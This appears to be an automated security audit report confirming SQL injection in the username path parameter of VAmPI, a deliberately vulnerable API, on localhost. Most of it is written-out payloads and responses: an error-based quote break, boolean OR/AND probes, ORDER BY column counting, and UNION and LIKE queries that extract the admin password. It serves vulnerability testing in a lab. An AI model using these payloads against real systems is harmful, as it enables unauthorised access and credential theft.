# H6 Independent Audit — SQL injection on GET /users/v1/{username}

**Campaign:** vampi-20260803-151653  
**Hypothesis:** User lookup interpolates the username path parameter into a raw SQL string, allowing SQL injection via GET /users/v1/{username}.  
**Class:** sqli  
**Target:** http://localhost:5300  
**Auditor method:** independent live probes (own payloads/markers; no verifier evidence consulted)  
**Verdict:** audited-confirmed

## Success criteria (pre-declared)

1. A single quote in `{username}` produces a SQL/database error that reveals the query is built by string interpolation (not parameterized).
2. A boolean tautology payload for a non-existent username returns real user data (HTTP 200), while a boolean contradiction returns not-found (HTTP 404).
3. Optionally, UNION-based extraction returns attacker-controlled or sensitive DB values in the JSON response.

## Baseline

```http
GET /users/v1/admin
→ 200 {"username": "admin", "email": "admin@mail.com"}

GET /users/v1/no_such_user_audit_h6
→ 404 { "status": "fail", "message": "User not found"}
```

## Probe 1 — Error-based (quote break)

**Request:** `GET /users/v1/audit_sqli_h6%27` (path username = `audit_sqli_h6'`)

**Result:** HTTP 500 Werkzeug/SQLAlchemy error page.

**Observed SQL (from error):**
```text
SELECT * FROM users WHERE username = 'audit_sqli_h6''
```

**Observation:** The path parameter is embedded inside single quotes with no parameterization or escaping. The trailing quote from the payload closes the string and leaves an unmatched quote (`''` / broken token), proving raw string concatenation into SQL. Stack frames name `User.get_user` → `db.session.execute(text(user_query))` under `/vampi/models/user_model.py`.

## Probe 2 — Boolean-based differential

| Payload (username path) | HTTP | Body |
|---|---|---|
| `nosuch' OR '1'='1` | 200 | `{"username": "name1", "email": "mail1@mail.com"}` |
| `nosuch' AND '1'='0` | 404 | `{ "status": "fail", "message": "User not found"}` |

Encoded examples:
```text
GET /users/v1/nosuch%27%20OR%20%271%27%3D%271   → 200 + real user
GET /users/v1/nosuch%27%20AND%20%271%27%3D%270  → 404
```

A non-existent username alone yields 404. Forcing the WHERE clause true returns the first matching row from `users`; forcing it false yields not-found. This is classic boolean SQLi with data disclosure, not a mere syntax glitch.

## Probe 3 — Column count (ORDER BY)

```text
admin' ORDER BY 5 --   → 200 (valid)
admin' ORDER BY 6 --   → 500 (out of range)
```

`SELECT * FROM users` has **5** columns (consistent with SQLite schema used by VAmPI).

## Probe 4 — UNION extraction of credentials

With 5-column UNION, password hashes/values can be reflected into the API JSON:

```text
GET /users/v1/{url-encoded: nosuch' UNION SELECT password, password, password, password, password FROM users WHERE username='admin'--}

→ 200 {"username": "pass1", "email": "pass1"}
```

Other UNION shapes also succeed, e.g.:
```text
nosuch' UNION SELECT password,email,password,password,password FROM users WHERE username='admin'--
→ 200 {"username": "admin@mail.com", "email": "pass1"}
```

Admin password material (`pass1`) is returned to an unauthenticated caller via the path parameter alone.

## Probe 5 — Boolean confirmation of password prefix

```text
admin' AND password LIKE 'pass%' --   → 200 {"username":"admin","email":"admin@mail.com"}
admin' AND password LIKE 'wrong%' --  → 404 User not found
```

Confirms injected predicates are evaluated against real column values.

## Conclusion

Independently reproduced: `GET /users/v1/{username}` is vulnerable to SQL injection because the username is concatenated into  
`SELECT * FROM users WHERE username = '<input>'`  
and executed via SQLAlchemy `text()`. Impact demonstrated:

- Error disclosure of full SQL
- Boolean control of result set
- UNION and boolean extraction of stored credentials (admin password `pass1`)

**audit_status:** audited-confirmed  
**method:** independent-subagent (live HTTP probes)
